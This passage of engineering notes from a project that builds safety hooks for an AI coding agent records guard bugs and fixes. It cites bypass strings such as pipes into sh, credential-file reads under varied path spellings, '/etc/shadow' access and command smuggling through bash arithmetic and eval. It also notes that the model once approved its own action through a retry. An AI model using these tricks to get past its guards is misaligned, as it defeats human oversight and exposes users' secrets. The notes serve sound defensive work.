  `/tmp/...` and CreateProcess runs only a bare `.exe` from PATH. Give native paths (`cygpath -m`),
  resolve tools with `shutil.which` (it honours PATHEXT), and make fakes `.cmd` on Windows (#328).
- **A `|` inside single quotes is a literal.** The pipe-into-shell rule denied format strings and sed
  expressions holding `|bash|`. Masking quoted pipes needs a quote-state scan, not a regex: an
  apostrophe inside double quotes must not swallow a later real pipe, and an unbalanced quote or a
  heredoc means no masking (#329).
- **A gate a retry can pass is not a human gate.** The approval gate allowed any retry, so the model
  approved itself. Only the user's prompt (UserPromptSubmit, same hook) may write the grant, and the
  grant file needs selfmod protection that includes `touch`, because it counts by existence (#326).

*Later the same day: review of #325–#329 before merge, then #331–#333.*

- **A scanner must give up on syntax it does not model.** The first #329 quote scanner masked a
  real `cat f | sh` in two ways. `"$(echo "it's")"` opens a fresh quoting context inside the
  `$( )`, and an apostrophe inside a `#` comment is not a quote. It now masks nothing when it sees
  `$(`, a backtick or an unquoted `#`. A false deny there is acceptable; a false allow is not.
- **Decide the hook event from the parsed field, never from a substring.** #326 picked its prompt
  branch with `case "$_INPUT" in *UserPromptSubmit*`. Any Bash command containing that word took
  the branch and was allowed. Read `.hook_event_name`: a tool call cannot set that top-level key.
- **An allow-list match must cover the whole argument list.** `eval` runs every argument, so
  `eval "$(brew shellenv)" "$(cat x)"` was neutralised on its first argument alone (#325). Anchor the
  match to the end of the simple command (`[;&|)]` or end of line).
- **`>|` is `>`.** A `>>?` redirect regex misses the noclobber override, and so did 4 guards
  (#331). A guard that splits commands on `|` also cuts `>|` in two, separating the redirect from
  its target; rewrite `>|` to `>` before splitting. Grep the whole tree for a pattern before fixing
  one instance.
- **Bash arithmetic executes its input.** `(( x > LAST ))` with `LAST='PATH[$(touch f)]'` read from
  a state file runs the command (#332: disk-watch). Check `case "$v" in *[!0-9]*)` before any
  `$(( ))` on a value read from disk.
- **A guard under `set -e` must fail closed.** On fork exhaustion `safety.sh` exited 128 with no
  output (5 of 12 runs with `ulimit -u` just above the live count). Claude Code blocks that only
  if `onFailure: block` is honoured. #333 adds a builtins-only EXIT trap that turns any rc other
  than 0/2 into a deny. Two more from the same audit:
  - `grep -q` returning more than 1 is an error, not "no match".
  - A pattern that starts with `--` needs `grep -e`, or it is read as an option and never matches.
    `--build-arg …TOKEN=` was dead.
- **A test harness can fail open too.** `test-quoted-pipe.sh` recorded every non-2 exit as
  "allow", so a crashed guard looked like a guard gap. Map anything other than 0/2 to an error.
- **Two PRs that each bump a count merge "cleanly" to the wrong number.** #326 and #328 each moved
  the full-mode hook count from 177 to 178, so git saw identical edits. The merge was 179 hooks
  with a test that still said 178. Run `test-install.sh` after merging any two hook-adding branches.

## Notes from 2026-11-19

- **Capture a real payload before trusting a field name.** Claude Code sends a Read's text as
  `tool_response.file.content`, not `.content` (checked live: `claude -p --settings` with a
  PostToolUse hook that writes stdin to a file). A scanner that reads the wrong key exits as if
  the output were clean; the injection scanner has done that on Read since it added Read. Test
  rows must use the captured shape, not a shape written from memory.
- **A guard can be correct and still never see the command.** The `safety.sh` fast path exited 0
  on every `git show` / `git log` / `git diff`, so the dotenv rules for `HEAD:<file>` were
  unreachable (#339). Likewise `cmd-normalize.sh` dropped the body of `script -c` / `flock -c` and
  the file of `xargs -a` before any rule ran (#341). When a rule seems right but the probe passes,
  trace what reaches it.
- **One file, many spellings, again.** `~/.aws//credentials`, `~/.aws/./credentials`,
  `cd ~/.aws && cat ./credentials` and a glob all named the same file and all passed (#339).
  Collapse `//` and `/./` once, before any path rule.
- **A replayed corpus counts its own noise.** avhn/secret's 4020 deny cases left 3045 allowed by
  us, but about two thirds were its fail-closed policy (it denies whatever it cannot parse). Only
  the 78 cases that stayed allowed on a serial re-run through every Bash hook were real misses.
  Re-run each miss alone; under load a timeout looks like an allow.
- **A test temp dir is not a Windows path.** `mktemp -d` gives `/tmp/tmp.X`, which native Windows
  python cannot open; a glob row found nothing and read as a guard gap. Wrap it in `native_path`
  (`tests/helpers.sh`).
- **Editing a shipped command means regenerating two files.** After changing
  `configs/commands/*.md`, run `tools/gen-plugin-commands.sh` and `tools/gen-commands-shipped.sh`,
  or `test-commands-migrate` and `test-shipped-command-scan` fail on a stale manifest.
- **A reviewer launch is not a review.** Every Agent launch in 60 transcripts came back
  `async_launched`; the claim gate counted the launch. It now waits for the completion
  notification (#337).

## Notes from 2026-11-22

- **A watchdog timeout is a verdict.** The detector budget (0.5 s then, now 2 s) allowed `cat /*/*/*/*/* ~/.docker/c*.json`
  because `glob.glob()` built 64,544 matches (3.6 s) before a `[:50]` cap. Use `iglob` + `islice`, and
  make every gate that admits a credential path also set `_CRED_PATH`, so an overrun asks (#354).
- **Windows joins keep the drive.** `os.path.join("C:/cwd", "/tmp/x")` is `C:/tmp/x` on native Windows
  Python. Convert an MSYS path with `native()` BEFORE joining it to a native one (#356). Git Bash
  also hands `/usr/bin/pip3` to python with backslashes, so a `/`-only separator regex misses it (#355).
- **Tests that time things fail under load; count instead.** At load 300–500 the statusline cache
  ratio fell to 1.52x and no two renders shared a wall-clock second. A python3 shim that counts
  starts, with the clock pinned (`SUPERCHARGER_SL_NOW`), answers the same question deterministically:
  cached 0/0/0, disabled 1/1/1 (#357).
- **Review merged work before building on it.** Three agents reviewing #341–#353 found 3 HIGH bugs
  (fail-open timeout, notebook Read unscanned, plural/wrapped `claude plugins disable`) in PRs whose
  rows all failed on master and whose CI was green. Rows prove what they test, not what they miss.
- **zsh `:r` applies inside double quotes.** `"$C:refs/heads/x"` still lost the `r`. Write `${C}:`.

## Notes from 2026-11-23

- **Data for native Windows python goes on stdin, not env.** Git Bash rewrites an env value that
  starts with `/` or has no spaces: `open("/etc/shadow")` reached python as
  `open("C:/Program Files/Git/etc/shadow")`, `http://e.x` as `http;\e.x` (run 45159143262).
  safety.sh sends the detector `raw NUL cmd NUL code` (#360, #363). Read stdin at startup, before
  any early exit, so the writer never meets a closed pipe.
- **`normalize_cmd` loses what some checks need.** It shortens a command word to its basename
  (`/tmp/h --bg` → `h --bg`) and strips leading `VAR=` assignments, so a check about a path being run,
  or `ANTHROPIC_MODEL=…`, must also look at the raw command (`$COMMAND` / `_INJ_SRC`) (#360, #362).
- **A hook's own crash must not read as "no verdict".** git-safety.sh exited 1 with empty stderr on an
  internal error, which Claude Code shows as "failed … No stderr output". An `ERR`/`EXIT` trap now
  blocks with a reason (#361). A custom EXIT trap replaces lib-suppress's timing trap, so call
  `_emit_hook_timing` from it when `HOOK_START_MS` is set.
- **An ask autopilot must not approve:** `SC_ASK_KEEP=1 sc_decision ask` (model ask, #362).
- **Probe on CI with a diagnostic, not a guess.** The #360 Windows row failed five times; three fixes
  were guesses (one "Python 3.13 isabs" theory, ruled out: the runner is 3.12.10). One `repr()` of
  what python received ended it.
